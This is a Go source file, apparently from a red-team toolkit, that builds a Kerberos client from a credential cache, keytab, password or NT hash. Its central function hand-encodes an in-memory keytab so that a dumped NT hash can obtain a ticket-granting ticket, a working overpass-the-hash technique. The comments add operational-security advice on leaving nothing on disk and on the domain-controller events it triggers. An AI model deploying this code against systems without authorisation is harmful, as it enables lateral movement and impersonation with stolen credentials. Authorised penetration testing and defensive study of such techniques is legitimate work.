// Package krbauth assembles a Kerberos client for an operator-supplied credential,
// so the rest of the tree can authenticate over SPNEGO/Negotiate without each
// caller re-implementing ticket acquisition.
//
// It answers the one question gokrb5 deliberately leaves open — *where does the
// ticket come from?* — with the four sources a red-team operator actually has, in
// a fixed precedence:
//
//  1. a credential CACHE (--ccache, or $KRB5CCNAME): what you have after
//     `kinit`, Impacket's getTGT.py, or a ticket extracted with Rubeus. Uses the
//     ticket as-is; no credential is sent to the KDC.
//  2. a KEYTAB FILE (--keytab): service accounts and machine accounts.
//  3. an NT HASH (overpass-the-hash): the hash is the RC4-HMAC long-term key, so
//     it can mint a real TGT. This makes ONE dumped hash work for both NTLM
//     pass-the-hash and Kerberos — see KeytabFromNTHash.
//  4. a PASSWORD: a plain AS-REQ.
//
// It also builds an in-memory krb5.conf from a realm and KDC, so nothing has to be
// written to disk on the target (P4) and no `/etc/krb5.conf` has to exist.
//
// SCOPE / NON-GOALS. This package acquires a client; it does not implement
// Kerberos. Delegation (S4U2Self/S4U2Proxy), PKINIT, FAST/armoring, cross-realm
// referral chasing and ticket forging are out of scope — pkg/relay's Kerberos
// bridge covers the relay/abuse side, and this is the plain "authenticate as this
// identity" path.
package krbauth

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"net"
	"os"
	"strings"
	"time"

	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/credentials"
	"github.com/jcmturner/gokrb5/v8/iana/etypeID"
	"github.com/jcmturner/gokrb5/v8/iana/nametype"
	"github.com/jcmturner/gokrb5/v8/keytab"
)

// NTHashLen is the length of an NT hash, which is also the length of an RC4-HMAC
// Kerberos long-term key — the identity that makes overpass-the-hash possible.
const NTHashLen = 16

// Config describes the identity and where to get a ticket for it.
type Config struct {
	// User is the bare account name (no realm, no domain prefix).
	User string
	// Realm is the Kerberos realm, conventionally UPPER-CASE (e.g. "CORP.LOCAL").
	// Required unless a ccache supplies the whole identity.
	Realm string
	// KDC is "host" or "host:port" of a domain controller. Optional when the
	// realm's KDC can be found by DNS; required in the common red-team case where
	// DNS does not resolve the SRV records from where the operator sits.
	KDC string

	// Exactly one credential source, in the precedence documented on the package.
	CCachePath string // a credential cache (or "" to honour $KRB5CCNAME)
	KeytabPath string
	NTHash     []byte // 16 bytes → overpass-the-hash
	Password   string
}

// Source names the credential source Resolve selected, for operator feedback and
// for the audit trail. It never contains secret material.
type Source string

const (
	SourceCCache   Source = "ccache"
	SourceKeytab   Source = "keytab"
	SourceNTHash   Source = "nthash(overpass-the-hash)"
	SourcePassword Source = "password"
)

// Validate checks the shape of the config without touching secrets.
func (c Config) Validate() error {
	if c.ccachePath() == "" {
		// Every non-ccache source needs an explicit identity; a ccache carries its
		// own principal.
		if strings.TrimSpace(c.User) == "" {
			return fmt.Errorf("krbauth: empty user")
		}
		if strings.TrimSpace(c.Realm) == "" {
			return fmt.Errorf("krbauth: empty realm (e.g. CORP.LOCAL)")
		}
	}
	if len(c.NTHash) != 0 && len(c.NTHash) != NTHashLen {
		return fmt.Errorf("krbauth: NT hash must be %d bytes, got %d", NTHashLen, len(c.NTHash))
	}
	n := 0
	for _, have := range []bool{c.ccachePath() != "", c.KeytabPath != "", len(c.NTHash) != 0, c.Password != ""} {
		if have {
			n++
		}
	}
	if n == 0 {
		return fmt.Errorf("krbauth: no credential source (need a ccache, keytab, NT hash or password)")
	}
	return nil
}

// ccachePath returns the explicit path or the conventional environment variable.
// KRB5CCNAME may carry a "FILE:" prefix, which is stripped.
func (c Config) ccachePath() string {
	p := c.CCachePath
	if p == "" {
		p = os.Getenv("KRB5CCNAME")
	}
	return strings.TrimPrefix(strings.TrimSpace(p), "FILE:")
}

// Resolve builds a logged-in Kerberos client and reports which source was used.
//
// For the ccache source no credential leaves the host: the existing ticket is
// reused. The other three perform a real AS-REQ against the KDC, which is
// observable (4768 on the DC) — the caller surfaces that trade-off.
func Resolve(c Config) (*client.Client, Source, error) {
	if err := c.Validate(); err != nil {
		return nil, "", err
	}
	conf, err := Krb5Conf(c.Realm, c.KDC)
	if err != nil {
		return nil, "", err
	}

	if p := c.ccachePath(); p != "" {
		cc, err := credentials.LoadCCache(p)
		if err != nil {
			return nil, "", fmt.Errorf("krbauth: load ccache %q: %w", p, err)
		}
		cl, err := client.NewFromCCache(cc, conf, client.DisablePAFXFAST(true))
		if err != nil {
			return nil, "", fmt.Errorf("krbauth: client from ccache: %w", err)
		}
		return cl, SourceCCache, nil
	}

	if c.KeytabPath != "" {
		kt, err := keytab.Load(c.KeytabPath)
		if err != nil {
			return nil, "", fmt.Errorf("krbauth: load keytab %q: %w", c.KeytabPath, err)
		}
		return client.NewWithKeytab(c.User, c.Realm, kt, conf, client.DisablePAFXFAST(true)),
			SourceKeytab, nil
	}

	if len(c.NTHash) != 0 {
		kt, err := KeytabFromNTHash(c.User, c.Realm, c.NTHash)
		if err != nil {
			return nil, "", err
		}
		return client.NewWithKeytab(c.User, c.Realm, kt, conf, client.DisablePAFXFAST(true)),
			SourceNTHash, nil
	}

	return client.NewWithPassword(c.User, c.Realm, c.Password, conf, client.DisablePAFXFAST(true)),
		SourcePassword, nil
}

// KeytabFromNTHash builds an in-memory keytab whose single entry carries the NT
// hash as an RC4-HMAC (etype 23) long-term key — i.e. **overpass-the-hash**.
//
// Why it is built by hand. For RC4-HMAC the Kerberos string-to-key function is
// exactly MD4(UTF16LE(password)), so an NT hash *is* the long-term key. gokrb5's
// keytab.AddEntry only accepts a password (it runs string-to-key for you) and its
// entry type is unexported, so a raw key cannot be injected that way. The keytab
// v2 wire format is small and stable, so this function emits it and hands it to
// gokrb5's own exported Unmarshal — public API only, no fork, and the encoder is
// verified byte-for-byte against gokrb5's own Marshal in the tests.
//
// The hash is credential material: it is never logged, and the returned keytab is
// in memory only (nothing is written to disk).
func KeytabFromNTHash(user, realm string, ntHash []byte) (*keytab.Keytab, error) {
	if len(ntHash) != NTHashLen {
		return nil, fmt.Errorf("krbauth: NT hash must be %d bytes, got %d", NTHashLen, len(ntHash))
	}
	if strings.TrimSpace(user) == "" || strings.TrimSpace(realm) == "" {
		return nil, fmt.Errorf("krbauth: overpass-the-hash needs both a user and a realm")
	}
	blob := encodeKeytab(user, realm, etypeID.RC4_HMAC, ntHash, time.Unix(0, 0), 1)
	kt := keytab.New()
	if err := kt.Unmarshal(blob); err != nil {
		return nil, fmt.Errorf("krbauth: build keytab from NT hash: %w", err)
	}
	return kt, nil
}

// encodeKeytab emits a single-entry keytab in the v2 (0x05 0x02) format, which is
// big-endian throughout. Layout mirrors gokrb5's entry.marshal:
//
//	header:  0x05 0x02
//	entry:   int32 length, then
//	         int16 num_components, counted realm, counted components…,
//	         int32 name_type, uint32 timestamp, uint8 kvno8,
//	         uint16 etype, uint16 keylen, key, uint32 kvno32
func encodeKeytab(user, realm string, etype int32, key []byte, ts time.Time, kvno uint32) []byte {
	var e bytes.Buffer
	be := binary.BigEndian

	put16 := func(v uint16) { var b [2]byte; be.PutUint16(b[:], v); e.Write(b[:]) }
	put32 := func(v uint32) { var b [4]byte; be.PutUint32(b[:], v); e.Write(b[:]) }
	counted := func(s string) { put16(uint16(len(s))); e.WriteString(s) }

	components := []string{user}
	put16(uint16(len(components))) // v2: the realm is NOT counted here
	counted(realm)
	for _, c := range components {
		counted(c)
	}
	put32(uint32(nametype.KRB_NT_PRINCIPAL))
	put32(uint32(ts.Unix()))
	e.WriteByte(uint8(kvno))
	put16(uint16(etype))
	put16(uint16(len(key)))
	e.Write(key)
	put32(kvno)

	var out bytes.Buffer
	out.Write([]byte{0x05, 0x02})
	var l [4]byte
	be.PutUint32(l[:], uint32(e.Len()))
	out.Write(l[:])
	out.Write(e.Bytes())
	return out.Bytes()
}

// Krb5Conf builds an in-memory krb5 configuration for one realm, so no file has to
// exist on the host running this (P4: nothing is written to disk).
//
// When kdc is empty the realm block is omitted and gokrb5 falls back to DNS SRV
// discovery — which usually fails from an operator's own position, hence the
// explicit KDC in practice. `dns_lookup_kdc = false` is set whenever a KDC is
// given so a broken resolver cannot override an explicit address.
func Krb5Conf(realm, kdc string) (*config.Config, error) {
	realm = strings.ToUpper(strings.TrimSpace(realm))
	var b strings.Builder
	b.WriteString("[libdefaults]\n")
	if realm != "" {
		b.WriteString(" default_realm = " + realm + "\n")
	}
	b.WriteString(" dns_lookup_realm = false\n")
	if kdc != "" {
		b.WriteString(" dns_lookup_kdc = false\n")
	}
	// RC4-HMAC is listed LAST and only to keep overpass-the-hash viable on estates
	// that still allow it; AES is preferred wherever the account has AES keys.
	b.WriteString(" default_tkt_enctypes = aes256-cts-hmac-sha1-96 aes128-cts-hmac-sha1-96 rc4-hmac\n")
	b.WriteString(" default_tgs_enctypes = aes256-cts-hmac-sha1-96 aes128-cts-hmac-sha1-96 rc4-hmac\n")
	b.WriteString(" udp_preference_limit = 1\n") // prefer TCP: large PACs break UDP
	if realm != "" && kdc != "" {
		if !strings.Contains(kdc, ":") {
			kdc = net.JoinHostPort(kdc, "88")
		}
		b.WriteString("\n[realms]\n " + realm + " = {\n  kdc = " + kdc + "\n }\n")
	}
	conf, err := config.NewFromString(b.String())
	if err != nil {
		return nil, fmt.Errorf("krbauth: krb5 config: %w", err)
	}
	return conf, nil
}

// DefaultSPN returns the service principal name for a WinRM/WS-Management
// endpoint. Windows registers WinRM under the HTTP service class (not WSMAN), and
// the host part must match the SPN as registered — an IP literal or a CNAME will
// not have one, which is the most common Kerberos failure in the field.
func DefaultSPN(host string) string {
	h := host
	if i := strings.Index(h, ":"); i >= 0 {
		h = h[:i]
	}
	return "HTTP/" + h
}

// RestGaps is the honesty contract for Kerberos client authentication.
func RestGaps() []string {
	return []string{
		"Kerberos needs a resolvable SPN: the target must be addressed by the name its SPN is registered under. An IP literal, a CNAME or an unregistered alias has no SPN and Kerberos cannot be used there at all (Windows itself falls back to NTLM in that case; this path reports an error instead of silently downgrading).",
		"The KDC must be reachable from the host doing the authentication (TCP/88). With `--via` that is the forward peer, not the operator — a documented OPSEC trade-off, and a frequent cause of a timeout that looks like a credential problem.",
		"Overpass-the-hash requires the estate to still accept RC4-HMAC for the AS-REQ. Where RC4 is disabled (or the account is AES-only), an NT hash cannot mint a TGT — use a ccache from a tool that already holds AES keys, or the account's password.",
		"An AS-REQ is observable: a password, keytab or NT-hash source authenticates to the KDC and leaves 4768 (and 4771 on failure) on the domain controller. Only the ccache source is quiet, because it reuses a ticket that already exists.",
		"Clock skew: Kerberos rejects a ticket outside (by default) five minutes of the KDC's time. A skewed rascal host fails with a cryptic KRB_AP_ERR_SKEW; there is no automatic correction here.",
		"No delegation (S4U2Self/S4U2Proxy), no PKINIT, no FAST/armoring, no cross-realm referral chasing. Ticket forging and relay abuse live in pkg/relay, not here.",
		"CCache parsing is gokrb5's: an MIT-format FILE: cache is supported; Windows LSA caches, KEYRING: and KCM: caches are not.",
	}
}
